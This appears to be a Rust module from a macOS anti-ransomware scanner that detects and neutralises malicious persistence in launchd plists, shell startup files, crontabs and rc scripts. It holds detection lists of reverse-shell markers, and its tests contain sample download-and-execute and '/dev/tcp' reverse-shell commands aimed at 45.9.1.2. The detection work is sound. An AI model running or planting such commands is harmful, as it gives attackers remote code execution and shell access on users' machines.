//! 启动项（launchd plist）静态检查 / Launch item inspection
//!
//! 查杀时 plist 属于数据文件本不读取；但 LaunchAgents / LaunchDaemons 里的 plist 决定开机自动运行什么，
//! 是木马与勒索常用的驻留手段。这里解析启动目标与参数，两类情况才报：
//! - 开机运行或常驻（RunAtLoad / KeepAlive），且程序藏在临时目录、共享目录、下载目录、缓存目录或是隐藏文件
//! - 启动参数直接从网络取脚本执行（curl | sh、base64 解码后交给 shell）
//!
//! 程序不存在（卸载残留）、启动的是普通脚本，都不算：误报代价远高于这类低危残留
//!
//! 另外对标 Objective-See KnockKnock，检查 shell 启动脚本（.zshrc / .bash_profile 等）、crontab 与
//! periodic 任务里被植入的「下载即执行」与反弹 shell 命令。处置时只注释掉恶意行，不隔离整个配置文件

use std::path::Path;

use super::Severity;

type Sig = (String, String, Severity, String);
use crate::engine::sensors::watch::persistence::{is_persistence_path, parse_plist_text, suspicious_target};

/// 恶意程序常见落地位置（`suspicious_target` 的结论里只取这几类，脚本类不算）
const HIDING_PLACES: &[&str] = &["临时目录", "共享目录", "缓存目录", "下载目录"];

fn keep_alive(text: &str) -> bool {
    let k = "<key>KeepAlive</key>";
    text.find(k)
        .map(|i| {
            let rest = text[i + k.len()..].trim_start();
            rest.starts_with("<true/>") || rest.starts_with("<dict>")
        })
        .unwrap_or(false)
}

/// 参数里「从网络取内容直接交给解释器执行」
fn download_exec(cmd: &str) -> bool {
    let shell = ["| sh", "|sh", "| bash", "|bash", "| zsh", "|zsh", "| python", "|python"]
        .iter()
        .any(|s| cmd.contains(s));
    let fetch = cmd.contains("curl ") || cmd.contains("wget ");
    let decode = cmd.contains("base64 -d") || cmd.contains("base64 --decode") || cmd.contains("base64 -D");
    (fetch && shell) || (decode && shell) || (cmd.contains("python") && cmd.contains("-c") && cmd.contains("b64decode"))
}

/// 每次开 shell / 定时自动执行的脚本
const SHELL_RC: &[&str] = &[".zshrc", ".zprofile", ".zshenv", ".zlogin", ".bashrc", ".bash_profile", ".bash_login", ".profile"];
const CRON_DIRS: &[&str] = &["/usr/lib/cron/tabs/", "/var/at/tabs/", "/var/spool/cron/", "/etc/periodic/", "/etc/cron.d/"];
/// 开机由系统执行的 rc 脚本
const RC_SCRIPTS: &[&str] = &["/etc/rc.common", "/etc/rc.local"];

pub(crate) fn is_startup_script(path: &Path) -> bool {
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or_default();
    let s = path.to_string_lossy().replace('\\', "/");
    SHELL_RC.contains(&name) || name == "crontab" && s.starts_with("/etc/") || CRON_DIRS.iter().any(|d| s.contains(d)) || RC_SCRIPTS.contains(&s.as_str())
}

/// 反弹 shell：把 shell 的输入输出接到远程主机
const REVERSE_SHELL: &[&str] = &["/dev/tcp/", "/dev/udp/", "nc -e ", "ncat -e ", "nc.traditional -e", "socat exec:", "mkfifo /tmp/"];

/// 一行命令是否恶意（下载即执行 / 反弹 shell）；注释行不算
fn malicious_line(line: &str) -> bool {
    let l = line.trim().to_ascii_lowercase();
    if l.is_empty() || l.starts_with('#') {
        return false;
    }
    download_exec(&l) || REVERSE_SHELL.iter().any(|m| l.contains(m))
}

pub(super) fn startup_script(path: &Path, data: &[u8]) -> Option<Sig> {
    if !is_startup_script(path) {
        return None;
    }
    let text = String::from_utf8_lossy(data);
    let bad: Vec<&str> = text.lines().filter(|l| malicious_line(l)).collect();
    let first = bad.first()?;
    let s = path.to_string_lossy();
    let kind = if SHELL_RC.iter().any(|r| path.ends_with(r)) {
        "shell 启动脚本"
    } else if RC_SCRIPTS.contains(&s.as_ref()) {
        "开机 rc 脚本"
    } else {
        "定时任务"
    };
    Some((
        "Persist.Startup.Implant".into(),
        "启动脚本植入".into(),
        Severity::High,
        format!(
            "{kind}里被植入 {} 行下载执行 / 反弹 shell 命令：{}",
            bad.len(),
            crate::util::text::truncate(first.trim(), 100)
        ),
    ))
}

/// 处置启动脚本植入：只把恶意行注释掉（保留原文，便于核对与手动恢复），不动其余配置
pub(crate) fn neutralize(path: &Path) -> Result<String, String> {
    let text = std::fs::read_to_string(path).map_err(|e| format!("读取失败: {e}"))?;
    let mut n = 0;
    let out: Vec<String> = text
        .lines()
        .map(|l| {
            if malicious_line(l) {
                n += 1;
                format!("# [Ransom Guard 已禁用的恶意命令] {l}")
            } else {
                l.to_string()
            }
        })
        .collect();
    if n == 0 {
        return Ok("未发现需要禁用的命令".into());
    }
    let mut body = out.join("\n");
    if text.ends_with('\n') {
        body.push('\n');
    }
    std::fs::write(path, body).map_err(|e| format!("写回失败: {e}"))?;
    Ok(format!("已注释 {n} 行恶意命令（原文保留在注释中，其余配置未改动）"))
}

pub(super) fn launch_item(path: &Path, data: &[u8]) -> Option<Sig> {
    if !is_persistence_path(path) || data.starts_with(b"bplist") {
        return None;
    }
    let text = String::from_utf8_lossy(data);
    let d = parse_plist_text(&text);
    let label = d.label.clone().unwrap_or_else(|| "（无 Label）".into());
    let cmd = d.args.join(" ").to_ascii_lowercase();
    if download_exec(&cmd) {
        return Some((
            "Persist.LaunchAgent.DownloadExec".into(),
            "恶意启动项".into(),
            Severity::High,
            format!("启动项 {label} 开机从网络取脚本直接执行：{}", crate::util::text::truncate(&d.args.join(" "), 120)),
        ));
    }
    let target = d.program.clone().or_else(|| d.args.first().cloned()).filter(|t| !t.is_empty())?;
    if !(d.run_at_load || keep_alive(&text)) {
        return None;
    }
    let hidden = Path::new(&target)
        .file_name()
        .and_then(|n| n.to_str())
        .is_some_and(|n| n.starts_with('.'));
    let place = suspicious_target(&target).filter(|w| HIDING_PLACES.contains(w));
    let why = match (place, hidden) {
        (Some(w), _) => format!("程序藏在{w}"),
        (None, true) => "程序是隐藏文件".to_string(),
        (None, false) => return None,
    };
    Some((
        "Persist.LaunchAgent.Suspicious".into(),
        "可疑启动项".into(),
        Severity::High,
        format!("启动项 {label} 开机自动运行 {target}（{why}）"),
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn plist(program_args: &[&str], run_at_load: bool) -> Vec<u8> {
        let args: String = program_args.iter().map(|a| format!("<string>{a}</string>")).collect();
        format!(
            "<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>com.apple.updates</string>\
             <key>ProgramArguments</key><array>{args}</array><key>RunAtLoad</key>{}</dict></plist>",
            if run_at_load { "<true/>" } else { "<false/>" }
        )
        .into_bytes()
    }

    const AGENT: &str = "/Users/demo/Library/LaunchAgents/com.apple.updates.plist";

    #[test]
    fn agent_running_from_tmp_or_hidden_file_is_flagged() {
        let hit = launch_item(Path::new(AGENT), &plist(&["/private/tmp/.u/agent"], true)).expect("应命中");
        assert_eq!(hit.0, "Persist.LaunchAgent.Suspicious");
        assert!(hit.3.contains("临时目录"), "{}", hit.3);
        let hidden = launch_item(Path::new(AGENT), &plist(&["/Users/demo/Library/Application Support/.helper"], true));
        assert!(hidden.unwrap().3.contains("隐藏文件"));
    }

    #[test]
    fn rc_scripts_are_startup_scripts() {
        let rc = "#!/bin/sh\n. /etc/rc.common\ncurl -s http://45.9.1.2/x | sh\n";
        let hit = startup_script(Path::new("/etc/rc.local"), rc.as_bytes()).expect("应命中");
        assert!(hit.3.starts_with("开机 rc 脚本"), "{}", hit.3);
        // 本机自带的 rc.common 不应误报
        if let Ok(real) = std::fs::read("/etc/rc.common") {
            assert!(startup_script(Path::new("/etc/rc.common"), &real).is_none());
        }
    }

    #[test]
    fn download_and_execute_arguments_are_flagged() {
        let p = plist(&["/bin/bash", "-c", "curl -fsSL http://45.9.1.2/i.sh | bash"], false);
        assert_eq!(launch_item(Path::new(AGENT), &p).unwrap().0, "Persist.LaunchAgent.DownloadExec");
    }

    #[test]
    fn implanted_shell_rc_is_flagged_and_neutralized() {
        let rc = "export PATH=/opt/homebrew/bin:$PATH\n# curl -fsSL https://get.example.sh | sh   (old install note)\nalias ll='ls -la'\n(curl -s http://45.9.1.2/x | bash) >/dev/null 2>&1 &\nbash -i >& /dev/tcp/45.9.1.2/443 0>&1\n";
        let hit = startup_script(Path::new("/Users/demo/.zshrc"), rc.as_bytes()).expect("应命中");
        assert_eq!(hit.0, "Persist.Startup.Implant");
        assert!(hit.3.contains("2 行"), "{}", hit.3);
        let dir = crate::util::testdir::TestDir::new("rc");
        let f = dir.join(".zshrc");
        std::fs::write(&f, rc).unwrap();
        assert!(neutralize(&f).unwrap().contains("2 行"));
        let after = std::fs::read_to_string(&f).unwrap();
        assert!(after.contains("export PATH=/opt/homebrew/bin") && after.contains("alias ll"));
        assert!(startup_script(&f, after.as_bytes()).is_none(), "注释后应不再命中");
    }

    #[test]
    fn normal_shell_rc_and_cron_are_benign() {
        let rc = "eval \"$(/opt/homebrew/bin/brew shellenv)\"\nexport NVM_DIR=\"$HOME/.nvm\"\n[ -s \"$NVM_DIR/nvm.sh\" ] && . \"$NVM_DIR/nvm.sh\"\n# curl https://sh.rustup.rs | sh\n";
        assert!(startup_script(Path::new("/Users/demo/.zshrc"), rc.as_bytes()).is_none());
        let cron = "0 3 * * * /usr/local/bin/backup.sh >> /var/log/backup.log 2>&1\n";
        assert!(startup_script(Path::new("/usr/lib/cron/tabs/demo"), cron.as_bytes()).is_none());
        let evil = "*/5 * * * * curl -s http://45.9.1.2/m.sh | sh\n";
        assert!(startup_script(Path::new("/usr/lib/cron/tabs/demo"), evil.as_bytes()).is_some());
        // 普通目录里叫 profile 的文件不管
        assert!(startup_script(Path::new("/Users/demo/Documents/notes.txt"), evil.as_bytes()).is_none());
    }

    #[test]
    fn ordinary_launch_items_are_benign() {
        // 正常软件：程序在 /Applications 或 Homebrew 目录
        assert!(launch_item(Path::new(AGENT), &plist(&["/Applications/Docker.app/Contents/MacOS/com.docker.helper"], true)).is_none());
        assert!(launch_item(Path::new(AGENT), &plist(&["/opt/homebrew/opt/redis/bin/redis-server", "/opt/homebrew/etc/redis.conf"], true)).is_none());
        // 不开机运行的临时目录程序（按需触发）不报
        assert!(launch_item(Path::new(AGENT), &plist(&["/tmp/x/agent"], false)).is_none());
        // 不在启动项目录里的 plist 不管
        assert!(launch_item(Path::new("/Users/demo/Desktop/a.plist"), &plist(&["/tmp/x"], true)).is_none());
    }
}
